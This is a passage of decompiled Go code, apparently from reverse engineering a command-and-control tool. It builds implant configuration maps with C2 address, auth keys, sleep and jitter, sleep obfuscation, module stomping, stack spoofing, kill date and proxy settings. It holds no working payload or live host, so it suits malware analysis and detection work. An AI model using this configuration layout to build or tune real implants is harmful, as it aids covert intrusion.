          {
            v417 = runtime.gcWriteBarrier2();
            v416 = v987;
            *v417 = v987;
            v417[1] = (void *)v415[1];
          }
          else
          {
            v416 = v987;
          }
          v415[1] = v416;
        }
        v965 = runtime.makemap(&`RTYPE_map[string]interface {}`, 11, 0);
        v418 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "c2_uri", 6);
        *v418 = v917;
        if ( dword_B89DB0 != 0 )
        {
          v420 = runtime.gcWriteBarrier2();
          v419 = (__int64)v985;
          *v420 = v985;
          v420[1] = (void *)v418[1];
        }
        else
        {
          v419 = (__int64)v985;
        }
        v418[1] = v419;
        v998 = runtime.convTstring(v961, v893);
        v421 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "port", 4);
        *v421 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v423 = runtime.gcWriteBarrier2();
          v422 = v998;
          *v423 = (void *)v998;
          v423[1] = (void *)v421[1];
        }
        else
        {
          v422 = v998;
        }
        v421[1] = v422;
        v424 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, &unk_84C0FF, 3);
        *v424 = &RTYPE_bool;
        if ( dword_B89DB0 != 0 )
        {
          v425 = (void *)v424[1];
          *runtime.gcWriteBarrier1() = v425;
        }
        v424[1] = v995;
        v426 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "type", 4);
        *v426 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v427 = (void *)v426[1];
          *runtime.gcWriteBarrier1() = v427;
        }
        v426[1] = &off_910ED0;
        v998 = runtime.convTstring(v984, v916);
        v428 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "useragent", 9);
        *v428 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v430 = runtime.gcWriteBarrier2();
          v429 = v998;
          *v430 = (void *)v998;
          v430[1] = (void *)v428[1];
        }
        else
        {
          v429 = v998;
        }
        v428[1] = v429;
        v431 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "die_offline", 11);
        *v431 = &RTYPE_bool;
        if ( dword_B89DB0 != 0 )
        {
          v432 = (void *)v431[1];
          *runtime.gcWriteBarrier1() = v432;
        }
        v431[1] = v992;
        v998 = runtime.convT64(v910);
        v433 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "sleep", 5);
        *v433 = &RTYPE_int;
        if ( dword_B89DB0 != 0 )
        {
          v435 = runtime.gcWriteBarrier2();
          v434 = v998;
          *v435 = (void *)v998;
          v435[1] = (void *)v433[1];
        }
        else
        {
          v434 = v998;
        }
        v433[1] = v434;
        v998 = runtime.convT64(v913);
        v436 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "delay_exec", 10);
        *v436 = &RTYPE_int;
        if ( dword_B89DB0 != 0 )
        {
          v438 = runtime.gcWriteBarrier2();
          v437 = v998;
          *v438 = (void *)v998;
          v438[1] = (void *)v436[1];
        }
        else
        {
          v437 = v998;
        }
        v436[1] = v437;
        v998 = runtime.convT64(v911);
        v439 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "jitter", 6);
        *v439 = &RTYPE_int;
        if ( dword_B89DB0 != 0 )
        {
          v441 = runtime.gcWriteBarrier2();
          v440 = v998;
          *v441 = (void *)v998;
          v441[1] = (void *)v439[1];
        }
        else
        {
          v440 = v998;
        }
        v439[1] = v440;
        v998 = runtime.convTstring(v963, v895);
        v442 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "obfsleep", 8);
        *v442 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v444 = runtime.gcWriteBarrier2();
          v443 = v998;
          *v444 = (void *)v998;
          v444[1] = (void *)v442[1];
        }
        else
        {
          v443 = v998;
        }
        v442[1] = v443;
        v998 = runtime.convTstring(v982, v914);
        v445 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "data_encoding", 13);
        *v445 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v447 = runtime.gcWriteBarrier2();
          v446 = v998;
          *v447 = (void *)v998;
          v447[1] = (void *)v445[1];
        }
        else
        {
          v446 = v998;
        }
        v445[1] = v446;
        if ( v905 != 0 )
        {
          v998 = runtime.convTstring(v977, v905);
          v448 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "proxy", 5);
          *v448 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v450 = runtime.gcWriteBarrier2();
            v449 = v998;
            *v450 = (void *)v998;
            v450[1] = (void *)v448[1];
          }
          else
          {
            v449 = v998;
          }
          v448[1] = v449;
          v998 = runtime.convTstring(v977, v905);
          v451 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "proxy", 5);
          *v451 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v453 = runtime.gcWriteBarrier2();
            v452 = v998;
            *v453 = (void *)v998;
            v453[1] = (void *)v451[1];
          }
          else
          {
            v452 = v998;
          }
          v451[1] = v452;
        }
        if ( v903 != 0 )
        {
          v998 = runtime.convTstring(v975, v903);
          v454 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "proxy_user", 10);
          *v454 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v456 = runtime.gcWriteBarrier2();
            v455 = v998;
            *v456 = (void *)v998;
            v456[1] = (void *)v454[1];
          }
          else
          {
            v455 = v998;
          }
          v454[1] = v455;
          v998 = runtime.convTstring(v975, v903);
          v457 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "proxy_user", 10);
          *v457 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v459 = runtime.gcWriteBarrier2();
            v458 = v998;
            *v459 = (void *)v998;
            v459[1] = (void *)v457[1];
          }
          else
          {
            v458 = v998;
          }
          v457[1] = v458;
        }
        if ( v904 != 0 )
        {
          v998 = runtime.convTstring(v976, v904);
          v460 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "proxy_pass", 10);
          *v460 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v462 = runtime.gcWriteBarrier2();
            v461 = v998;
            *v462 = (void *)v998;
            v462[1] = (void *)v460[1];
          }
          else
          {
            v461 = v998;
          }
          v460[1] = v461;
          v998 = runtime.convTstring(v976, v904);
          v463 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "proxy_pass", 10);
          *v463 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v465 = runtime.gcWriteBarrier2();
            v464 = v998;
            *v465 = (void *)v998;
            v465[1] = (void *)v463[1];
          }
          else
          {
            v464 = v998;
          }
          v463[1] = v464;
        }
        if ( v889 != 0 )
        {
          v998 = runtime.convTstring(v955, v889);
          v466 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "stomp", 5);
          *v466 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v468 = runtime.gcWriteBarrier2();
            v467 = v998;
            *v468 = (void *)v998;
            v468[1] = (void *)v466[1];
          }
          else
          {
            v467 = v998;
          }
          v466[1] = v467;
          v998 = runtime.convTstring(v955, v889);
          v469 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "stomp", 5);
          *v469 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v471 = runtime.gcWriteBarrier2();
            v470 = v998;
            *v471 = (void *)v998;
            v471[1] = (void *)v469[1];
          }
          else
          {
            v470 = v998;
          }
          v469[1] = v470;
        }
        if ( v878 != 0 )
        {
          v998 = runtime.convTstring(v944, v878);
          v472 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "exec_method", 11);
          *v472 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v474 = runtime.gcWriteBarrier2();
            v473 = v998;
            *v474 = (void *)v998;
            v474[1] = (void *)v472[1];
          }
          else
          {
            v473 = v998;
          }
          v472[1] = v473;
          v998 = runtime.convTstring(v944, v878);
          v475 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "exec_method", 11);
          *v475 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v477 = runtime.gcWriteBarrier2();
            v476 = v998;
            *v477 = (void *)v998;
            v477[1] = (void *)v475[1];
          }
          else
          {
            v476 = v998;
          }
          v475[1] = v476;
        }
        if ( v880 != 0 )
        {
          v998 = runtime.convTstring(v946, v880);
          v478 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "entrypoint", 10);
          *v478 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v480 = runtime.gcWriteBarrier2();
            v479 = v998;
            *v480 = (void *)v998;
            v480[1] = (void *)v478[1];
          }
          else
          {
            v479 = v998;
          }
          v478[1] = v479;
          v998 = runtime.convTstring(v946, v880);
          v481 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "entrypoint", 10);
          *v481 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v483 = runtime.gcWriteBarrier2();
            v482 = v998;
            *v483 = (void *)v998;
            v483[1] = (void *)v481[1];
          }
          else
          {
            v482 = v998;
          }
          v481[1] = v482;
        }
        if ( v879 != 0 )
        {
          v998 = runtime.convTstring(v945, v879);
          v484 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "entrypoint_offset", 17);
          *v484 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v486 = runtime.gcWriteBarrier2();
            v485 = v998;
            *v486 = (void *)v998;
            v486[1] = (void *)v484[1];
          }
          else
          {
            v485 = v998;
          }
          v484[1] = v485;
          v998 = runtime.convTstring(v945, v879);
          v487 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "entrypoint_offset", 17);
          *v487 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v489 = runtime.gcWriteBarrier2();
            v488 = v998;
            *v489 = (void *)v998;
            v489[1] = (void *)v487[1];
          }
          else
          {
            v488 = v998;
          }
          v487[1] = v488;
        }
        if ( v892 != 0 )
        {
          v998 = runtime.convTstring(v958, v892);
          v490 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "rop_dll", 7);
          *v490 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v492 = runtime.gcWriteBarrier2();
            v491 = v998;
            *v492 = (void *)v998;
            v492[1] = (void *)v490[1];
          }
          else
          {
            v491 = v998;
          }
          v490[1] = v491;
          v998 = runtime.convTstring(v958, v892);
          v493 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "rop_dll", 7);
          *v493 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v495 = runtime.gcWriteBarrier2();
            v494 = v998;
            *v495 = (void *)v998;
            v495[1] = (void *)v493[1];
          }
          else
          {
            v494 = v998;
          }
          v493[1] = v494;
        }
        if ( v890 != 0 )
        {
          v998 = runtime.convTstring(v956, v890);
          v496 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "stack_chain", 11);
          *v496 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v498 = runtime.gcWriteBarrier2();
            v497 = v998;
            *v498 = (void *)v998;
            v498[1] = (void *)v496[1];
          }
          else
          {
            v497 = v998;
          }
          v496[1] = v497;
          v998 = runtime.convTstring(v956, v890);
          v499 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "stack_chain", 11);
          *v499 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v501 = runtime.gcWriteBarrier2();
            v500 = v998;
            *v501 = (void *)v998;
            v501[1] = (void *)v499[1];
          }
          else
          {
            v500 = v998;
          }
          v499[1] = v500;
        }
        if ( v908 != 0 )
        {
          v998 = runtime.convTstring(v979, v908);
          v502 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "fallback", 8);
          *v502 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v504 = runtime.gcWriteBarrier2();
            v503 = v998;
            *v504 = (void *)v998;
            v504[1] = (void *)v502[1];
          }
          else
          {
            v503 = v998;
          }
          v502[1] = v503;
          v998 = runtime.convTstring(v979, v908);
          v505 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "fallback", 8);
          *v505 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v507 = runtime.gcWriteBarrier2();
            v506 = v998;
            *v507 = (void *)v998;
            v507[1] = (void *)v505[1];
          }
          else
          {
            v506 = v998;
          }
          v505[1] = v506;
          v998 = runtime.convT64(v907);
          v508 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "fallback_counter", 16);
          *v508 = &RTYPE_int;
          if ( dword_B89DB0 != 0 )
          {
            v510 = runtime.gcWriteBarrier2();
            v509 = v998;
            *v510 = (void *)v998;
            v510[1] = (void *)v508[1];
          }
          else
          {
            v509 = v998;
          }
          v508[1] = v509;
          v998 = runtime.convT64(v907);
          v511 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "fallback_counter", 16);
          *v511 = &RTYPE_int;
          if ( dword_B89DB0 != 0 )
          {
            v513 = runtime.gcWriteBarrier2();
            v512 = v998;
            *v513 = (void *)v998;
            v513[1] = (void *)v511[1];
          }
          else
          {
            v512 = v998;
          }
          v511[1] = v512;
        }
        if ( v899 != 0 )
        {
          v998 = runtime.convTstring(v971, v899);
          v514 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "killdate", 8);
          *v514 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v516 = runtime.gcWriteBarrier2();
            v515 = v998;
            *v516 = (void *)v998;
            v516[1] = (void *)v514[1];
          }
          else
          {
            v515 = v998;
          }
          v514[1] = v515;
          v998 = runtime.convTstring(v971, v899);
          v517 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "killdate", 8);
          *v517 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v519 = runtime.gcWriteBarrier2();
            v518 = v998;
            *v519 = (void *)v998;
            v519[1] = (void *)v517[1];
          }
          else
          {
            v518 = v998;
          }
          v517[1] = v518;
        }
        if ( v901 != 0 )
        {
          v998 = runtime.convTstring(v973, v901);
          v520 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "key_strategy_type", 17);
          *v520 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v522 = runtime.gcWriteBarrier2();
            v521 = v998;
            *v522 = (void *)v998;
            v522[1] = (void *)v520[1];
          }
          else
          {
            v521 = v998;
          }
          v520[1] = v521;
          v998 = runtime.convTstring(v973, v901);
          v523 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "key_strategy_type", 17);
          *v523 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v525 = runtime.gcWriteBarrier2();
            v524 = v998;
            *v525 = (void *)v998;
            v525[1] = (void *)v523[1];
          }
          else
          {
            v524 = v998;
          }
          v523[1] = v524;
        }
        if ( v900 != 0 )
        {
          v998 = runtime.convTstring(v972, v900);
          v526 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "key_strategy_value", 18);
          *v526 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v528 = runtime.gcWriteBarrier2();
            v527 = v998;
            *v528 = (void *)v998;
            v528[1] = (void *)v526[1];
          }
          else
          {
            v527 = v998;
          }
          v526[1] = v527;
          v998 = runtime.convTstring(v972, v900);
          v529 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "key_strategy_value", 18);
          *v529 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v531 = runtime.gcWriteBarrier2();
            v530 = v998;
            *v531 = (void *)v998;
            v531[1] = (void *)v529[1];
          }
          else
          {
            v530 = v998;
          }
          v529[1] = v530;
        }
        if ( v896 != 0 && v897 != 0 )
        {
          v998 = runtime.convTstring(v966, v896);
          v532 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "mutate_data_method", 18);
          *v532 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v534 = runtime.gcWriteBarrier2();
            v533 = v998;
            *v534 = (void *)v998;
            v534[1] = (void *)v532[1];
          }
          else
          {
            v533 = v998;
          }
          v532[1] = v533;
          v998 = runtime.convTstring(v966, v896);
          v535 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "mutate_data_method", 18);
          *v535 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v537 = runtime.gcWriteBarrier2();
            v536 = v998;
            *v537 = (void *)v998;
            v537[1] = (void *)v535[1];
          }
          else
          {
            v536 = v998;
          }
          v535[1] = v536;
          v998 = runtime.convTstring(v967, v897);
          v538 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "mutate_data_file", 16);
          *v538 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v540 = runtime.gcWriteBarrier2();
            v539 = v998;
            *v540 = (void *)v998;
            v540[1] = (void *)v538[1];
          }
          else
          {
            v539 = v998;
          }
          v538[1] = v539;
          v998 = runtime.convTstring(v967, v897);
          v541 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "mutate_data_file", 16);
          *v541 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v543 = runtime.gcWriteBarrier2();
            v542 = v998;
            *v543 = (void *)v998;
            v543[1] = (void *)v541[1];
          }
          else
          {
            v542 = v998;
          }
          v541[1] = v542;
        }
        v1053 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "prepend", 7);
        if ( v1053._1 != 0 )
        {
          if ( *(RTYPE **)v1053._0 != &RTYPE_string )
            runtime.panicdottypeE(*(_QWORD *)v1053._0, &RTYPE_string, &`RTYPE_interface {}`);
          v960 = *(_QWORD **)(v1053._0 + 8LL);
          v998 = runtime.convTstring(*v960, v960[1]);
          v544 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "prepend", 7);
          *v544 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v546 = runtime.gcWriteBarrier2();
            v545 = v998;
            *v546 = (void *)v998;
            v546[1] = (void *)v544[1];
          }
          else
          {
            v545 = v998;
          }
          v544[1] = v545;
          v998 = runtime.convTstring(*v960, v960[1]);
          v547 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "prepend", 7);
          *v547 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v549 = runtime.gcWriteBarrier2();
            v548 = v998;
            *v549 = (void *)v998;
            v549[1] = (void *)v547[1];
          }
          else
          {
            v548 = v998;
          }
          v547[1] = v548;
        }
        v1054 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "append", 6);
        if ( v1054._1 != 0 )
        {
          if ( *(RTYPE **)v1054._0 != &RTYPE_string )
            runtime.panicdottypeE(*(_QWORD *)v1054._0, &RTYPE_string, &`RTYPE_interface {}`);
          v991 = *(_QWORD **)(v1054._0 + 8LL);
          v998 = runtime.convTstring(*v991, v991[1]);
          v550 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "append", 6);
          *v550 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v552 = runtime.gcWriteBarrier2();
            v551 = v998;
            *v552 = (void *)v998;
            v552[1] = (void *)v550[1];
          }
          else
          {
            v551 = v998;
          }
          v550[1] = v551;
          v998 = runtime.convTstring(*v991, v991[1]);
          v553 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "append", 6);
          *v553 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v555 = runtime.gcWriteBarrier2();
            v554 = v998;
            *v555 = (void *)v998;
            v555[1] = (void *)v553[1];
          }
          else
          {
            v554 = v998;
          }
          v553[1] = v554;
        }
        v1055 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "prepend_response", 16);
        if ( v1055._1 != 0 )
        {
          if ( *(RTYPE **)v1055._0 != &RTYPE_string )
            runtime.panicdottypeE(*(_QWORD *)v1055._0, &RTYPE_string, &`RTYPE_interface {}`);
          v959 = *(_QWORD **)(v1055._0 + 8LL);
          v998 = runtime.convTstring(*v959, v959[1]);
          v556 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "prepend_response", 16);
          *v556 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v558 = runtime.gcWriteBarrier2();
            v557 = v998;
            *v558 = (void *)v998;
            v558[1] = (void *)v556[1];
          }
          else
          {
            v557 = v998;
          }
          v556[1] = v557;
          v998 = runtime.convTstring(*v959, v959[1]);
          v559 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "prepend_response", 16);
          *v559 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v561 = runtime.gcWriteBarrier2();
            v560 = v998;
            *v561 = (void *)v998;
            v561[1] = (void *)v559[1];
          }
          else
          {
            v560 = v998;
          }
          v559[1] = v560;
        }
        v1056 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "append_response", 15);
        if ( v1056._1 != 0 )
        {
          if ( *(RTYPE **)v1056._0 != &RTYPE_string )
            runtime.panicdottypeE(*(_QWORD *)v1056._0, &RTYPE_string, &`RTYPE_interface {}`);
          v990 = *(_QWORD **)(v1056._0 + 8LL);
          v998 = runtime.convTstring(*v990, v990[1]);
          v562 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "append_response", 15);
          *v562 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v564 = runtime.gcWriteBarrier2();
            v563 = v998;
            *v564 = (void *)v998;
            v564[1] = (void *)v562[1];
          }
          else
          {
            v563 = v998;
          }
          v562[1] = v563;
          v998 = runtime.convTstring(*v990, v990[1]);
          v565 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "append_response", 15);
          *v565 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v567 = runtime.gcWriteBarrier2();
            v566 = v998;
            *v567 = (void *)v998;
            v567[1] = (void *)v565[1];
          }
          else
          {
            v566 = v998;
          }
          v565[1] = v566;
        }
        v1057 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "empty_response", 14);
        if ( v1057._1 != 0 )
        {
          if ( *(RTYPE **)v1057._0 != &RTYPE_string )
            runtime.panicdottypeE(*(_QWORD *)v1057._0, &RTYPE_string, &`RTYPE_interface {}`);
          v980 = *(_QWORD **)(v1057._0 + 8LL);
          v998 = runtime.convTstring(*v980, v980[1]);
          v568 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v969, "empty_response", 14);
          *v568 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v570 = runtime.gcWriteBarrier2();
            v569 = v998;
            *v570 = (void *)v998;
            v570[1] = (void *)v568[1];
          }
          else
          {
            v569 = v998;
          }
          v568[1] = v569;
          v998 = runtime.convTstring(*v980, v980[1]);
          v571 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "empty_response", 14);
          *v571 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v573 = runtime.gcWriteBarrier2();
            v572 = v998;
            *v573 = (void *)v998;
            v573[1] = (void *)v571[1];
          }
          else
          {
            v572 = v998;
          }
          v571[1] = v572;
        }
        if ( v920 != 0 )
        {
          v998 = runtime.convTstring(v986, v920);
          v574 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "host", 4);
          *v574 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v576 = runtime.gcWriteBarrier2();
            v575 = v998;
            *v576 = (void *)v998;
            v576[1] = (void *)v574[1];
          }
          else
          {
            v575 = v998;
          }
          v574[1] = v575;
        }
        else
        {
          v998 = runtime.convTstring(v978, v906);
          v577 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "host", 4);
          *v577 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v579 = runtime.gcWriteBarrier2();
            v578 = v998;
            *v579 = (void *)v998;
            v579[1] = (void *)v577[1];
          }
          else
          {
            v578 = v998;
          }
          v577[1] = v578;
        }
        v580 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v969, "c2_authkeys", 11);
        if ( (RTYPE *)*v580 != &`RTYPE_[]string` )
          runtime.panicdottypeE(*v580, &`RTYPE_[]string`, &`RTYPE_interface {}`);
        if ( *(_QWORD *)(v580[1] + 8LL) != 0 )
        {
          v581 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v969, "c2_authkeys", 11);
          if ( (RTYPE *)*v581 != &`RTYPE_[]string` )
            runtime.panicdottypeE(*v581, &`RTYPE_[]string`, &`RTYPE_interface {}`);
          v582 = v581[1];
          if ( *(_QWORD *)(v582 + 8) == 0 )
            runtime.panicIndex(0, &`RTYPE_[]string`, 0);
          v998 = runtime.convTstring(**(_QWORD **)v582, *(_QWORD *)(*(_QWORD *)v582 + 8LL));
          v583 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "c2_auth", 7);
          *v583 = &RTYPE_string;
          if ( dword_B89DB0 != 0 )
          {
            v585 = runtime.gcWriteBarrier2();
            v584 = v998;
            *v585 = (void *)v998;
            v585[1] = (void *)v583[1];
          }
          else
          {
            v584 = v998;
          }
          v583[1] = v584;
        }
        v1058 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v933, "request_headers", 15);
        if ( v1058._1 != 0 )
        {
          v887 = *(_QWORD *)v1058._0;
          v952 = *(void **)(v1058._0 + 8LL);
          v586 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v965, "request_headers", 15);
          *v586 = v887;
          if ( dword_B89DB0 != 0 )
          {
            v588 = runtime.gcWriteBarrier2();
            v587 = v952;
            *v588 = v952;
            v588[1] = (void *)v586[1];
          }
          else
          {
            v587 = v952;
          }
          v586[1] = v587;
        }
        if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v939, v872)._1 == 0 )
        {
          v589 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v939, v872);
          *v589 = &`RTYPE_map[string]interface {}`;
          if ( dword_B89DB0 != 0 )
          {
            v591 = runtime.gcWriteBarrier2();
            v590 = v965;
            *v591 = (void *)v965;
            v591[1] = (void *)v589[1];
          }
          else
          {
            v590 = v965;
          }
          v589[1] = v590;
        }
        v592 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59100, v939, v872);
        *v592 = &`RTYPE_map[string]interface {}`;
        if ( dword_B89DB0 != 0 )
        {
          v594 = runtime.gcWriteBarrier2();
          v593 = v969;
          *v594 = (void *)v969;
          v594[1] = (void *)v592[1];
        }
        else
        {
          v593 = v969;
        }
        v592[1] = v593;
        v1009 = ($33484C10A0EBE053485FF0C3276BF33D *)runtime.newobject(&RTYPE_$5DFD42A867B7F8C413C43A9969058FBF);
        v1009->.F = (uintptr)main.ratel_config_parser.func4;
        if ( dword_B89DB0 != 0 )
        {
          v596 = runtime.gcWriteBarrier1();
          v595 = (void *)v969;
          *v596 = (void *)v969;
        }
        else
        {
          v595 = (void *)v969;
        }
        v1009->.autotmp_534 = v595;
        v1009->.autotmp_535.len = v872;
        if ( dword_B89DB0 == 0 )
        {
          v597 = v939;
          goto LABEL_829;
        }
LABEL_828:
        v598 = runtime.gcWriteBarrier1();
        v597 = v939;
        *v598 = v939;
        goto LABEL_829;
      }
      v968 = runtime.makemap(&`RTYPE_map[string]interface {}`, 21, 0);
      v998 = runtime.convTstring(v978, v906);
      v599 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "host", 4);
      *v599 = &RTYPE_string;
      v995 = (char *)&unk_B2D6C0 + 8 * v859;
      v994 = (char *)&unk_B2D6C0 + 8 * v861;
      v993 = (char *)&unk_B2D6C0 + 8 * v865;
      v992 = (char *)&unk_B2D6C0 + 8 * v863;
      if ( dword_B89DB0 != 0 )
      {
        v601 = runtime.gcWriteBarrier2();
        v600 = v998;
        *v601 = (void *)v998;
        v601[1] = (void *)v599[1];
      }
      else
      {
        v600 = v998;
      }
      v599[1] = v600;
      v998 = runtime.convTstring(v961, v893);
      v602 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v968, "port", 4);
      *v602 = &RTYPE_string;
      if ( dword_B89DB0 != 0 )
      {
        v604 = runtime.gcWriteBarrier2();
        v603 = v998;
        *v604 = (void *)v998;
        v604[1] = (void *)v602[1];
      }
      else
      {
        v603 = v998;
      }
      v602[1] = v603;
      v998 = runtime.convTstring(v962, v894);
